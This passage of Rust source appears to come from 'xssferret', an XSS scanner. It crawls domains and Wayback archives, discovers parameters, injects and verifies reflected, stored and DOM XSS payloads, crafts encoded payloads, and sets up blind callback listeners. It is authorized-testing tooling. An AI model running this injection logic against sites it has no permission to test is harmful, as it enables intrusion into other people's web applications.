fn output_report(report: &Report, format: &Format, output: &Option<String>) -> Result<()> {
    let out = match format {
        Format::Json => serde_json::to_string_pretty(report)?,
        Format::Text => print_text(report, output.is_none() && ui::stdout_color()),
        Format::Html => html_report(report),
    };
    match output {
        Some(path) => { std::fs::write(path, &out)?; eprintln!("{} report written to {path}", ui::e_tag("OK")); }
        None => println!("{out}"),
    }
    Ok(())
}

/// Dedupe findings across targets: same host+path+param+status is
/// one issue however many query values / check pages surfaced it.
/// Keeps the highest-confidence occurrence, counts the rest in
/// `occurrences`. Returns how many duplicates were removed.
fn dedupe_findings(targets: &mut [UrlReport]) -> usize {
    use std::collections::BTreeMap as Map;
    let mut best: Map<(String, String, String), (usize, usize)> = Map::new();
    let mut counts: Map<(String, String, String), usize> = Map::new();
    for (ti, t) in targets.iter().enumerate() {
        for (fi, f) in t.findings.iter().enumerate() {
            let key = finding_key(f);
            *counts.entry(key.clone()).or_default() += 1;
            match best.get(&key) {
                None => { best.insert(key, (ti, fi)); }
                Some(&(bti, bfi)) => {
                    if f.confidence > targets[bti].findings[bfi].confidence {
                        best.insert(key, (ti, fi));
                    }
                }
            }
        }
    }
    let keepers: std::collections::BTreeSet<(usize, usize)> =
        best.values().copied().collect();
    let mut removed = 0usize;
    for (ti, t) in targets.iter_mut().enumerate() {
        let mut kept: Vec<Finding> = Vec::new();
        for (fi, mut f) in t.findings.drain(..).enumerate() {
            if keepers.contains(&(ti, fi)) {
                f.occurrences = counts.get(&finding_key(&f)).copied().unwrap_or(1);
                kept.push(f);
            } else {
                removed += 1;
            }
        }
        t.findings = kept;
    }
    removed
}

fn finding_key(f: &Finding) -> (String, String, String) {
    let path = Url::parse(&f.url)
        .map(|u| format!("{}://{}{}", u.scheme(),
            u.host_str().unwrap_or(""), u.path()))
        .unwrap_or_else(|_| f.url.clone());
    (path, f.parameter.clone(), f.status.clone())
}

fn summarize(targets: &[UrlReport], verify_ran: bool) -> BTreeMap<String, usize> {
    let mut summary: BTreeMap<String, usize> = BTreeMap::new();
    summary.insert("targets".into(), targets.len());
    for t in targets {
        for f in &t.findings {
            *summary.entry(f.status.clone()).or_default() += 1;
            if f.is_confirmed_status() {
                *summary.entry("confirmed".into()).or_default() += 1;
                if f.confidence >= 80 {
                    *summary.entry("high_confidence".into()).or_default() += 1;
                }
            }
            if verify_ran
                && (f.status == "reflected_unencoded" || f.status == "stored_unencoded") {
                let key = match f.verified {
                    Some(true) => "verified",
                    Some(false) => "not_verified",
                    None => "verify_skipped",
                };
                *summary.entry(key.into()).or_default() += 1;
            }
        }
        *summary.entry("dom_high".into()).or_default() +=
            t.dom_findings.iter().filter(|d| d.confidence == "high").count();
        *summary.entry("dom_confirmed".into()).or_default() += t.dom_dynamic_hits.len();
    }
    summary
}

async fn run_scan(client: &reqwest::Client, urls: Vec<String>, args: &ScanArgs,
                  crawl: Option<crawler::CrawlReport>) -> Result<Report> {
    let mut targets: Vec<UrlReport> = Vec::new();
    if args.threads > 1 && urls.len() > 1 {
        let sem = std::sync::Arc::new(tokio::sync::Semaphore::new(args.threads));
        let mut set = tokio::task::JoinSet::new();
        for (i, u) in urls.iter().enumerate() {
            let (client, args, sem, u) = (client.clone(), args.clone(), sem.clone(), u.clone());
            set.spawn(async move {
                let _permit = sem.acquire_owned().await.ok();
                (i, scan_url(&client, &u, &args).await)
            });
        }
        let mut indexed: Vec<(usize, UrlReport)> = Vec::new();
        while let Some(j) = set.join_next().await {
            if let Ok(x) = j {
                if args.progress {
                    eprintln!("{} {} {}", ui::e_step(&format!("scan {}/{}", indexed.len() + 1, urls.len())), ui::progress_bar(indexed.len() + 1, urls.len(), 20), x.1.url);
                }
                indexed.push(x);
            }
        }
        indexed.sort_by_key(|(i, _)| *i);
        targets = indexed.into_iter().map(|(_, t)| t).collect();
    } else {
        for (i, u) in urls.iter().enumerate() {
            if args.progress { eprintln!("{} {} {u}", ui::e_step(&format!("scan {}/{}", i + 1, urls.len())), ui::progress_bar(i + 1, urls.len(), 20)); }
            targets.push(scan_url(client, u, args).await);
        }
    }
    if (args.verify && !args.no_verify) || args.dynamic_dom {
        verify_findings(&mut targets, args).await;
    }
    let duplicates_removed = if args.no_dedupe { 0 } else { dedupe_findings(&mut targets) };
    let mut summary = summarize(&targets, args.verify && !args.no_verify);
    if duplicates_removed > 0 {
        summary.insert("duplicates_removed".into(), duplicates_removed);
    }
    Ok(Report { tool: "xssferret", version: env!("CARGO_PKG_VERSION"),
        targets, summary, crawl, domain: None, remediation: remediation() })
}

fn make_client(timeout: u64) -> Result<reqwest::Client> {
    Ok(reqwest::Client::builder()
        .timeout(Duration::from_secs(timeout))
        .user_agent("xssferret (authorized testing)")
        .build()?)
}


/// Build a scan target URL from a discovered form (fields=test).
fn form_target_url(form: &crawler::Form) -> Option<String> {
    let mut u = Url::parse(&form.action).ok()?;
    if form.fields.is_empty() { return None; }
    let existing: Vec<String> = u.query_pairs().map(|(k, _)| k.into_owned()).collect();
    for f in &form.fields {
        if !existing.contains(f) {
            u.query_pairs_mut().append_pair(f, "test");
        }
    }
    Some(u.to_string())
}

/// Stored check-page discovery. Default: listing/admin-looking pages
/// from the crawl (cap 10) when no --stored-url was given.
/// `--stored-all-pages`: EVERY discovered page (the crawl pool
/// includes robots/sitemap seeds, so this is sitemap-wide), merged
/// with any explicit --stored-url pages.
fn stored_autodiscover(scan: &mut ScanArgs, crawl: &crawler::CrawlReport) {
    if !scan.stored {
        return;
    }
    let mut pool = crawl.discovered_urls.clone();
    pool.extend(crawl.in_scope_urls.iter().cloned());
    pool.extend(crawl.pages_visited.iter().map(|pg| pg.url.clone()));
    if scan.stored_all_pages {
        let mut pages = domain::stored_check_pages(&pool, true);
        for u in &scan.stored_urls {
            if !pages.contains(u) {
                pages.push(u.clone());
            }
        }
        scan.stored_urls = pages;
        eprintln!("{} --stored-all-pages: re-checking {} discovered/sitemap page(s)",
            ui::e_tag("stored"), scan.stored_urls.len());
    } else if scan.stored_urls.is_empty() {
        scan.stored_urls = domain::stored_check_pages(&pool, false);
        if !scan.stored_urls.is_empty() {
            eprintln!("{} auto-discovered {} listing/admin check page(s): {:?}",
                ui::e_tag("stored"), scan.stored_urls.len(), scan.stored_urls);
        }
    }
}

fn merge_into(base: &mut Report, other: Report) {
    base.targets.extend(other.targets);
    for (k, v) in other.summary {
        if k == "targets" {
            *base.summary.entry(k).or_default() += v;
        } else {
            *base.summary.entry(k).or_default() += v;
        }
    }
}

/// Exact dedupe (preserves first-seen order and distinct query values,
/// unlike domain::dedupe_urls which collapses by path + param-name set).
fn dedupe_exact(urls: impl IntoIterator<Item = String>) -> Vec<String> {
    let mut seen = std::collections::BTreeSet::new();
    let mut out = Vec::new();
    for u in urls {
        let u = u.trim().to_string();
        if !u.is_empty() && seen.insert(u.clone()) {
            out.push(u);
        }
    }
    out
}

/// Write discovered URLs one per line (exact-deduped) to `path`,
/// creating parent directories if needed. Returns count written.
fn write_urls_file(path: &str, urls: impl IntoIterator<Item = String>) -> Result<usize> {
    let urls = dedupe_exact(urls);
    if let Some(parent) = std::path::Path::new(path).parent() {
        if !parent.as_os_str().is_empty() {
            std::fs::create_dir_all(parent)
                .with_context(|| format!("creating directory for --urls-out {path}"))?;
        }
    }
    let mut body = urls.join("\n");
    if !body.is_empty() { body.push('\n'); }
    std::fs::write(path, body).with_context(|| format!("writing --urls-out {path}"))?;
    Ok(urls.len())
}

/// Write the domain sweep's discovered URLs to --urls-out (unless
/// --no-urls-out) and record it in the report. Called right after the
/// crawl (so the file exists early) and again before scanning with the
/// param/form targets included.
fn save_domain_urls(args: &DomainArgs, drep: &mut domain::DomainReport,
                    urls: impl IntoIterator<Item = String>) -> Result<()> {
    if args.no_urls_out {
        drep.urls_file = None;
        drep.urls_saved = 0;
        return Ok(());
    }
    let n = write_urls_file(&args.urls_out, urls)?;
    drep.urls_file = Some(args.urls_out.clone());
    drep.urls_saved = n;
    eprintln!("    {} {n} discovered URL(s) saved to {}", ui::e_tag("OK"), args.urls_out);
    Ok(())
}

/// `domain` command: fetch ALL URLs, then test everything.
async fn run_domain(args: DomainArgs) -> Result<()> {
    let start = domain::normalize_target(&args.target).map_err(anyhow::Error::msg)?;
    let rate_limiter = ratelimit::RateLimiter::new(args.rate_limit);
    let client = make_client(args.timeout)?;
    let fetcher = crawler::Fetcher { client: &client, cookie: args.cookie.as_deref(),
        headers: &args.headers, rate_limiter: rate_limiter.clone() };
    let custom_payloads = resolve_custom_payloads(
        &args.payload, &args.payload_file, &args.payload_template,
        args.blind.as_deref())?;
    let login_config = resolve_login(&args.login_url, &args.username,
        &args.password_env, &args.login_steps, &args.totp_env)?;
    if !custom_payloads.is_empty() {
        eprintln!("{} custom payloads: {} loaded (tried before built-ins)", ui::e_tag("*"), custom_payloads.len());
    }
    let mut drep = domain::DomainReport { target: start.to_string(),
        urls_only: args.urls_only, ..Default::default() };
    eprintln!("{} {} {start}", ui::e_cyan("==="), ui::e_bold("xssferret domain:"));

    // 1) Wayback CDX archive URLs (seeds)
    let mut seeds: Vec<Url> = Vec::new();
    if !args.no_wayback {
        eprintln!("{} wayback CDX archive URLs...", ui::e_step("1/5"));
        let (wb, note) = domain::wayback_urls(&client, &start, args.include_subdomains, 5000, &rate_limiter).await;
        if let Some(n) = note { drep.notes.push(n.clone()); eprintln!("    {}", ui::e_dim(&format!("note: {n}"))); }
        eprintln!("    {} {} archived URL(s)", ui::e_tag("OK"), wb.len());
        // Drop dead archive URLs (404/410/unreachable) before they
        // waste crawl budget; param'd URLs are checked first.
        // Default: live-check ALL archived URLs (bounded concurrency
        // + rate limiter keep it polite). --wayback-check-limit N
        // caps it; --no-wayback-check skips it entirely.
        let check_limit = if args.wayback_check_all || args.wayback_check_limit == 0 {
            usize::MAX
        } else {
            args.wayback_check_limit
        };
        let wb = if args.no_wayback_check || wb.is_empty() {
            wb
        } else {
            let (kept, dead) = domain::filter_live_urls_concurrent(
                &fetcher, wb, check_limit,
                args.wayback_check_concurrency.max(1)).await;
            drep.wayback_dead_filtered = dead;
            if dead > 0 {
                eprintln!("    {} {dead} dead archived URL(s) filtered by live pre-check",
                    ui::e_tag("warn"));
                drep.notes.push(format!(
                    "wayback live pre-check dropped {dead} dead URL(s) ({})",
                    if check_limit == usize::MAX {
                        "all archived URLs checked".to_string()
                    } else {
                        format!("checked up to {}", args.wayback_check_limit)
                    }));
            }
            kept
        };
        drep.wayback_urls = wb.len();
        seeds.extend(wb.iter().filter_map(|u| Url::parse(u).ok()));
    }
    // 2) Common-path probing (seeds)
    if !args.no_common_paths {
        eprintln!("{} probing {} common paths...", ui::e_step("2/5"), domain::COMMON_PATHS.len());
        let found = domain::probe_common_paths(&fetcher, &start).await;
        eprintln!("    {} {} path(s) exist (non-404)", ui::e_tag("OK"), found.len());
        drep.common_paths_found = found.clone();
        seeds.extend(found.iter().filter_map(|u| Url::parse(u).ok()));
    }
    // 3) Deep crawl (robots/sitemap + links + forms + JS mining [+render])
    eprintln!("{} crawling (max {} pages, depth {}, subdomains={})...",
        ui::e_step("3/5"), args.max_pages, args.depth, args.include_subdomains);
    let render_opts = (args.render || args.render_interact || args.render_type
        || login_config.is_some()).then(|| crawler::RenderOpts {
        chrome_path: args.chrome_path.clone(),
        timeout: Duration::from_secs(args.timeout),
        interact: args.render_interact,
        type_text: args.render_type,
        login: login_config.clone() });
    let crawl = crawler::crawl_opts(&fetcher, &start, crawler::CrawlOpts {
        max_pages: args.max_pages,
        max_depth: Some(args.depth),
        include_subdomains: args.include_subdomains,
        render: render_opts,
        extra_seeds: seeds,
        progress: true,
        allow_cross_origin_scripts: args.allow_cross_origin_scripts,
    }).await;
    if let Some(note) = &crawl.render_note { drep.notes.push(note.clone()); }
    drep.crawled_pages = crawl.pages_visited.len();
    drep.rendered_pages = crawl.rendered_pages;
    drep.forms_found = crawl.forms_found.len();
    drep.js_endpoints = crawl.js_endpoints.len();
    eprintln!("    {} {} pages ({} rendered), {} forms, {} JS endpoints, {} discovered URLs", ui::e_tag("OK"),
        drep.crawled_pages, drep.rendered_pages, drep.forms_found,
        drep.js_endpoints, crawl.discovered_urls.len());

    // Collect every URL we know about
    let mut all_urls: Vec<String> = Vec::new();
    all_urls.push(start.to_string());
    all_urls.extend(crawl.discovered_urls.iter().cloned());
    all_urls.extend(crawl.in_scope_urls.iter().cloned());
    all_urls.extend(drep.common_paths_found.iter().cloned());
    for ep in &crawl.js_endpoints {
        if let Ok(abs) = start.join(ep) { all_urls.push(abs.to_string()); }
    }
    let raw_urls = all_urls.clone();
    let all_urls = domain::dedupe_urls(all_urls);
    drep.discovered_urls = all_urls.len();
    // Save discovered URLs to urls.txt (or --urls-out) BEFORE any scanning
    save_domain_urls(&args, &mut drep, raw_urls.iter().cloned())?;

    // 4) Parameter discovery on discovered paths
    let mut param_targets: Vec<String> = Vec::new();
    if args.urls_only {
        eprintln!("{} parameter discovery skipped (--urls-only)", ui::e_step("4/5"));
    } else if !args.no_param_discovery {
        eprintln!("{} parameter discovery ({} common params per path)...", ui::e_step("4/5"), domain::COMMON_PARAMS.len());
        let (targets, found) = domain::discover_params(&fetcher, &all_urls, 60).await;
        eprintln!("    {} {} reflecting parameter(s) discovered", ui::e_tag("OK"), found.len());
        drep.params_discovered = found;
        param_targets = targets;
        // Non-reflecting params: stored/blind marker pass. Runs when
        // --stored or a blind callback is in play (it plants markers).
        if args.stored || args.blind.is_some() {
            let check_pages = domain::stored_check_pages(&all_urls, args.stored_all_pages);
            let (st_targets, st_found) = domain::discover_params_stored(
                &fetcher, &all_urls, &check_pages, 60, args.blind.as_deref()).await;
            let confirmed = st_found.iter().filter(|f| f.ends_with("(stored)")).count();
            eprintln!("    {} {} stored/blind parameter candidate(s) ({} stored-confirmed)",
                ui::e_tag("stored"), st_found.len(), confirmed);
            if confirmed > 0 {
                drep.notes.push(format!(
                    "param discovery: {confirmed} non-reflecting param(s) confirmed stored via marker"));
            }
            for f in st_found {
                if !drep.params_discovered.contains(&f) {
                    drep.params_discovered.push(f);
                }
            }
            for tg in st_targets {
                if !param_targets.contains(&tg) {
                    param_targets.push(tg);
                }
            }
        }
    } else {
        eprintln!("{} parameter discovery skipped", ui::e_step("4/5"));
    }

    // Assemble scan targets: every param'd URL + form targets + DOM pages
    let mut get_targets: Vec<String> = Vec::new();
    let mut post_targets: Vec<String> = Vec::new();
    for u in &all_urls {
        if let Ok(parsed) = Url::parse(u) {
            if domain::is_static_asset(&parsed) { continue; }
            if parsed.query().is_some() || !param_targets.contains(u) {
                get_targets.push(u.clone());
            }
        }
    }
    get_targets.extend(param_targets.iter().cloned());
    for form in &crawl.forms_found {
        if let Some(t) = form_target_url(form) {
            if form.method == "POST" { post_targets.push(t); } else { get_targets.push(t); }
        }
    }
    let mut get_targets = domain::dedupe_urls(get_targets);
    let mut post_targets = domain::dedupe_urls(post_targets);
    // Final urls file: everything discovered + param/form targets,
    // still before scanning starts (and before --max-scan-targets caps)
    let mut file_urls = raw_urls.clone();
    file_urls.extend(param_targets.iter().cloned());
    file_urls.extend(get_targets.iter().cloned());
    file_urls.extend(post_targets.iter().cloned());
    save_domain_urls(&args, &mut drep, file_urls)?;
    if args.urls_only {
        drep.scan_targets = 0;
        drep.post_form_targets = 0;
        drep.notes.push("--urls-only: URLs fetched and saved, no scanning performed".into());
        eprintln!("{} --urls-only: skipping scan. Reuse with: xssferret scan --list {}",
            ui::e_step("5/5"),
            if args.no_urls_out { "<urls file>" } else { &args.urls_out });
        let report = Report { tool: "xssferret", version: env!("CARGO_PKG_VERSION"),
            targets: Vec::new(),
            summary: BTreeMap::from([("targets".into(), 0),
                ("urls_saved".into(), drep.urls_saved)]),
            crawl: Some(crawl), domain: Some(drep), remediation: remediation() };
        return output_report(&report, &args.format, &args.output);
    }
    if args.max_scan_targets > 0 {
        get_targets.truncate(args.max_scan_targets);
        post_targets.truncate(args.max_scan_targets);
    }
    drep.scan_targets = get_targets.len() + post_targets.len();
    drep.post_form_targets = post_targets.len();

    let mut scan = ScanArgs {
        url: None, list: None, param: None, blind: args.blind.clone(), blind_inject: false,
        payload: args.payload.clone(), payload_file: args.payload_file.clone(),
        payload_template: args.payload_template.clone(),
        custom_payloads: custom_payloads.clone(),
        reflect_only: false, verify: !args.no_verify, no_verify: args.no_verify,
        no_dedupe: args.no_dedupe,
        chrome_path: args.chrome_path.clone(), verify_timeout: 15,
        cookie: args.cookie.clone(), headers: args.headers.clone(),
        timeout: args.timeout, delay: 0, post: false, json: false,
        per_char: args.per_char, scan_headers: false, encoders: args.encoders,
        dynamic_dom: args.dynamic_dom, threads: args.threads.max(1),
        rate_limit: args.rate_limit, stored: args.stored,
        stored_urls: Vec::new(), stored_wait: 0,
        stored_hosts: args.stored_hosts.clone(),
        stored_all_pages: args.stored_all_pages,
        allow_cross_origin_scripts: args.allow_cross_origin_scripts,
        render: args.render, render_interact: args.render_interact,
        render_type: args.render_type,
        login_url: args.login_url.clone(), username: args.username.clone(),
        password_env: args.password_env.clone(),
        login_steps: args.login_steps.clone(), totp_env: args.totp_env.clone(),
        login_config: login_config.clone(),
        progress: true, rate_limiter: rate_limiter.clone(),
        format: args.format.clone(), output: args.output.clone(),
    };
    stored_autodiscover(&mut scan, &crawl);
    drep.stored_check_pages = scan.stored_urls.clone();

    // 5) Test everything: GET targets, then POST forms
    eprintln!("{} scanning {} target(s) ({} POST forms) + DOM...",
        ui::e_step("5/5"), drep.scan_targets, drep.post_form_targets);
    let mut report = run_scan(&client, get_targets, &scan, Some(crawl)).await?;
    if !post_targets.is_empty() {
        let mut post_scan = scan.clone();
        post_scan.post = true;
        let post_report = run_scan(&client, post_targets, &post_scan, None).await?;
        merge_into(&mut report, post_report);
    }
    // DOM-only pages report "no query parameters" -- that is not an error here
    for t in &mut report.targets {
        if t.error.as_deref() == Some("no query parameters to test (add ?q=test or --param)") {
            t.error = None;
        }
    }
    report.domain = Some(drep);
    output_report(&report, &args.format, &args.output)
}

#[tokio::main]
async fn main() -> Result<()> {
    // Banner before clap handles --help/--version (clap prints + exits
    // inside parse()); honor --no-banner / --color / NO_COLOR from argv.
    let argv: Vec<String> = std::env::args().collect();
    let no_banner = argv.iter().any(|a| a == "--no-banner");
    if let Some(pos) = argv.iter().position(|a| a == "--color") {
        if let Some(v) = argv.get(pos + 1) {
            ui::init(match v.as_str() {
                "always" => ui::ColorChoice::Always,
                "never" => ui::ColorChoice::Never,
                _ => ui::ColorChoice::Auto,
            });
        }
    }
    if argv.iter().any(|a| a == "--color=always") {
        ui::init(ui::ColorChoice::Always);
    } else if argv.iter().any(|a| a == "--color=never") {
        ui::init(ui::ColorChoice::Never);
    }
    // --theme before clap too, so the help banner uses it
    let theme_arg = argv.iter().position(|a| a == "--theme")
        .and_then(|pos| argv.get(pos + 1).cloned())
        .or_else(|| argv.iter().find_map(|a| a.strip_prefix("--theme=").map(|s| s.to_string())));
    if let Some(name) = theme_arg {
        if let Some(th) = ui::Theme::parse(&name) {
            ui::init_theme(th);
        }
    }
    let help_or_version = argv.iter().skip(1)
        .any(|a| matches!(a.as_str(), "-h" | "--help" | "-V" | "--version"));
    if help_or_version {
        ui::print_help_banner(no_banner);
    }
    let cli = Cli::parse();
    ui::init(cli.color.into());
    ui::init_theme(cli.theme.into());
    if !help_or_version {
        ui::print_startup_banner(cli.no_banner);
    }
    match cli.cmd {
        Cmd::Crawl { url, max_pages, cookie, headers, timeout, render, render_interact, render_type, login_url, username, password_env, login_steps, totp_env, allow_cross_origin_scripts, depth, include_subdomains, chrome_path, rate_limit, format, output, urls_out, no_urls_out, urls_only } => {
            let client = make_client(timeout)?;
            let start = Url::parse(&url).context("bad URL")?;
            let fetcher = crawler::Fetcher { client: &client, cookie: cookie.as_deref(), headers: &headers,
                rate_limiter: ratelimit::RateLimiter::new(rate_limit) };
            let login_config = resolve_login(&login_url, &username, &password_env,
                &login_steps, &totp_env)?;
            let render_opts = (render || render_interact || render_type
                || login_config.is_some()).then(|| crawler::RenderOpts {
                chrome_path, timeout: Duration::from_secs(timeout),
                interact: render_interact, type_text: render_type, login: login_config });
            let crawl = crawler::crawl_opts(&fetcher, &start, crawler::CrawlOpts {
                max_pages, max_depth: depth, include_subdomains,
                render: render_opts, extra_seeds: Vec::new(), progress: false,
                allow_cross_origin_scripts }).await;
            if let Some(note) = &crawl.render_note { eprintln!("{}", ui::e_dim(&format!("note: {note}"))); }
            if !no_urls_out {
                let mut urls: Vec<String> = vec![start.to_string()];
                urls.extend(crawl.discovered_urls.iter().cloned());
                urls.extend(crawl.in_scope_urls.iter().cloned());
                urls.extend(crawl.pages_visited.iter().map(|pg| pg.url.clone()));
                urls.extend(crawl.forms_found.iter().map(|f| f.action.clone()));
                for ep in &crawl.js_endpoints {
                    if let Ok(abs) = start.join(ep) { urls.push(abs.to_string()); }
                }
                let n = write_urls_file(&urls_out, urls)?;
                eprintln!("{} urls: {n} discovered URL(s) saved to {urls_out}{}", ui::e_tag("OK"),
                    if urls_only { " (--urls-only)" } else { "" });
            }
            match format {
                Format::Json => {
                    let out = serde_json::to_string_pretty(&crawl)?;
                    match &output { Some(p) => std::fs::write(p, out)?, None => println!("{out}") }
                }
                _ => {
                    println!("{} {} pages ({} rendered), {} forms, {} JS-mined endpoints", ui::tag("+"),
                        crawl.pages_visited.len(), crawl.rendered_pages,
                        crawl.forms_found.len(), crawl.js_endpoints.len());
                    for f in &crawl.forms_found {
                        println!("    {} form -> {}  fields={:?}", ui::cyan("->"), f.action, f.fields);
                    }
                    for e in crawl.js_endpoints.iter().take(30) {
                        println!("    {} js endpoint -> {e}", ui::cyan("->"));
                    }
                    for u in &crawl.in_scope_urls { println!("    {u}"); }
                }
            }
            Ok(())
        }
        Cmd::Dom { url, dynamic, allow_cross_origin_scripts, chrome_path, cookie, headers, timeout, format, output } => {
            let client = make_client(timeout)?;
            let mut args = ScanArgs {
                url: Some(url.clone()), list: None, param: None, blind: None,
                blind_inject: false, payload: Vec::new(), payload_file: Vec::new(),
                payload_template: Vec::new(), custom_payloads: Vec::new(),
                reflect_only: true, verify: false, no_verify: true, no_dedupe: false,
                chrome_path: chrome_path.clone(), verify_timeout: 15,
                cookie: cookie.clone(), headers: headers.clone(), timeout, delay: 0,
                post: false, json: false, per_char: false, scan_headers: false,
                encoders: false, dynamic_dom: dynamic, threads: 1,
                rate_limit: 0.0, stored: false, stored_urls: Vec::new(),
                stored_wait: 0, stored_hosts: Vec::new(),
                stored_all_pages: false, allow_cross_origin_scripts,
                render: false, render_interact: false, render_type: false,
                login_url: None, username: None, password_env: None,
                login_steps: None, totp_env: None, login_config: None,
                progress: false, rate_limiter: None,
                format: format.clone(), output: output.clone(),
            };
            let _ = &mut args;
            let mut rep = scan_url(&client, &url, &args).await;
            rep.error = None; // dom scan doesn't need params
            rep.findings.clear();
            let mut targets = vec![rep];
            if dynamic { verify_findings(&mut targets, &args).await; }
            let report = Report { tool: "xssferret", version: env!("CARGO_PKG_VERSION"),
                summary: BTreeMap::from([("targets".into(), 1)]),
                targets, crawl: None, domain: None, remediation: remediation() };
            output_report(&report, &format, &output)
        }
        Cmd::Blind { callback, label } => {
            let set = blind::generate(&callback, &label);
            println!("{} token: {} (saved to {} for hit lookup)", ui::tag("+"), ui::bold(&set.token), set.token_db);
            for p in &set.payloads { println!("    {p}"); }
            println!("{} also try placing payloads in headers: {:?}", ui::tag("+"), set.also_try_in_headers);
            Ok(())
        }
        Cmd::Listen { host, port, webhook, tunnel, oob_poll, oob_interval, oob_token_env } =>
            blind::listen(&host, port, webhook, tunnel, oob_poll, oob_interval, oob_token_env).await,
        Cmd::Domain(args) => run_domain(args).await,
        Cmd::Full { url, max_pages, max_scan_targets, mut scan } => {
            scan.login_config = resolve_login(
                &scan.login_url, &scan.username, &scan.password_env,
                &scan.login_steps, &scan.totp_env)?;
            scan.custom_payloads = resolve_custom_payloads(
                &scan.payload, &scan.payload_file, &scan.payload_template,
                scan.blind.as_deref())?;
            scan.rate_limiter = ratelimit::RateLimiter::new(scan.rate_limit);
            let client = make_client(scan.timeout)?;
            let start = Url::parse(&url).context("bad URL")?;
            println!("{} {} crawl {}", ui::cyan("==="), ui::cyan("[1/2]"), ui::cyan("==="));
            let fetcher = crawler::Fetcher { client: &client, cookie: scan.cookie.as_deref(),
                headers: &scan.headers, rate_limiter: scan.rate_limiter.clone() };
            let render_opts = (scan.render || scan.render_interact || scan.render_type
                || scan.login_config.is_some()).then(|| crawler::RenderOpts {
                chrome_path: scan.chrome_path.clone(),
                timeout: Duration::from_secs(scan.timeout),
                interact: scan.render_interact,
                type_text: scan.render_type,
                login: scan.login_config.clone() });
            let crawl = crawler::crawl_opts(&fetcher, &start, crawler::CrawlOpts {
                max_pages, render: render_opts, progress: true,
                allow_cross_origin_scripts: scan.allow_cross_origin_scripts,
                ..Default::default() }).await;
            stored_autodiscover(&mut scan, &crawl);
            println!("{} {} pages ({} rendered), {} forms, {} JS endpoints", ui::tag("+"),
                crawl.pages_visited.len(), crawl.rendered_pages,
                crawl.forms_found.len(), crawl.js_endpoints.len());
            let mut candidates: Vec<String> = vec![url.clone()];
            for u in crawl.discovered_urls.iter().chain(crawl.in_scope_urls.iter()) {
                if u.contains('?') && !candidates.contains(u) { candidates.push(u.clone()); }
            }
            for form in &crawl.forms_found {
                if let Some(t) = form_target_url(form) {
                    if !candidates.contains(&t) { candidates.push(t); }
                }
            }
            scan.progress = true;
            candidates.truncate(max_scan_targets.max(1));
            println!("{} {} scan {} target(s) + DOM {}", ui::cyan("==="), ui::cyan("[2/2]"), candidates.len(), ui::cyan("==="));
            let report = run_scan(&client, candidates, &scan, Some(crawl)).await?;
            output_report(&report, &scan.format, &scan.output)
        }
        Cmd::Payloads { context, blind, payload, payload_file, payload_template,
                        encode, tag, event, attr, js } => {
            let ctx = match context.as_str() {
                "attribute_double" => Context::AttributeDouble,
                "attribute_single" => Context::AttributeSingle,
                "attribute_unquoted" => Context::AttributeUnquoted,
                "script" => Context::Script,
                "comment" => Context::Comment,
                "url_attribute" => Context::UrlAttribute,
                "css_context" => Context::Css,
                "textarea" => Context::Textarea,
                "title" => Context::Title,
                "xmp" => Context::Xmp,
                _ => Context::Html,
            };
            // Validate crafting inputs up front
            if let Some(tg) = &tag {
                if tg.is_empty() || !tg.chars().next().unwrap().is_ascii_alphabetic()
                    || !tg.chars().all(|c| c.is_ascii_alphanumeric() || c == '-') {
                    anyhow::bail!("bad --tag '{tg}' (letters/digits/- only, e.g. svg)");
                }
            }
            if let Some(ev) = &event {
                let evl = ev.to_ascii_lowercase();
                if !evl.starts_with("on") || evl.len() < 3
                    || !evl.chars().all(|c| c.is_ascii_alphabetic()) {
                    anyhow::bail!("bad --event '{ev}' (e.g. onload, onerror, onmouseover)");
                }
            }
            if let Some(at) = &attr {
                if at.contains('>') || at.contains('\n') {
                    anyhow::bail!("bad --attr '{at}' (single attribute, no '>', e.g. src=x)");
                }
            }
            for enc in &encode {
                if payloads::encode_named(enc, "x").is_none() {
                    anyhow::bail!("bad --encode '{enc}' (one of: {})",
                        payloads::ENCODE_NAMES.join("|"));
                }
            }
            let custom = resolve_custom_payloads(
                &payload, &payload_file, &payload_template, blind.as_deref())?;
            let mut bases: Vec<String> = custom;
            if tag.is_some() || event.is_some() || attr.is_some() {
                let tg = tag.as_deref().unwrap_or("svg");
                let prefix = payloads::context_prefix(&ctx);
                bases.extend(payloads::craft(tg, event.as_deref(), attr.as_deref(), &js)
                    .into_iter().map(|v| format!("{prefix}{v}")));
            }
            if bases.is_empty() {
                bases = payloads::for_context(&ctx);
            }
            let bases = dedupe_exact(bases);
            if encode.is_empty() {
                for p in &bases { println!("{p}"); }
            } else {
                let mut variants: Vec<String> = Vec::new();
                for enc in &encode {
                    for p in &bases {
                        variants.push(payloads::encode_named(enc, p).unwrap());
                    }
                }
                for p in dedupe_exact(variants) { println!("{p}"); }
            }
            if let Some(cb) = blind {
                let set = blind::generate(&cb, "payloads");
                println!("\n# blind callback payloads (token {})", set.token);
                for p in &set.payloads { println!("{p}"); }
            }
            Ok(())
        }
        Cmd::Scan(mut args) => {
            args.login_config = resolve_login(
                &args.login_url, &args.username, &args.password_env,
                &args.login_steps, &args.totp_env)?;
            args.custom_payloads = resolve_custom_payloads(
                &args.payload, &args.payload_file, &args.payload_template,
                args.blind.as_deref())?;
            if !args.custom_payloads.is_empty() {
                eprintln!("{} custom payloads: {} loaded (tried before built-ins)",
                    ui::e_tag("*"), args.custom_payloads.len());
            }
            args.rate_limiter = ratelimit::RateLimiter::new(args.rate_limit);
            let mut urls: Vec<String> = Vec::new();
            if let Some(u) = &args.url {
                urls.push(u.clone());
            }
            if let Some(list) = &args.list {
                let text = if list == "-" {
                    use std::io::Read;
                    let mut buf = String::new();
                    std::io::stdin().read_to_string(&mut buf)?;
                    buf
                } else {
                    std::fs::read_to_string(list).context("reading --list file")?
                };
                urls.extend(
                    text.lines()
                        .map(|l| l.trim().to_string())
                        .filter(|l| !l.is_empty() && !l.starts_with('#')),
                );
            }
            if urls.is_empty() {
                anyhow::bail!("give a URL or --list <file>");
            }
            let client = make_client(args.timeout)?;
            if args.stored && (args.stored_urls.is_empty() || args.stored_all_pages) {
                if let Some(first) = urls.first().and_then(|u| Url::parse(u).ok()) {
                    eprintln!("{} {} from crawl...", ui::e_tag("stored"),
                        if args.stored_all_pages {
                            "discovering ALL sitemap/crawl pages for stored re-check"
                        } else {
                            "auto-discovering listing/admin pages"
                        });
                    let fetcher = crawler::Fetcher { client: &client,
                        cookie: args.cookie.as_deref(), headers: &args.headers,
                        rate_limiter: args.rate_limiter.clone() };
                    let crawl = crawler::crawl_opts(&fetcher, &first, crawler::CrawlOpts {
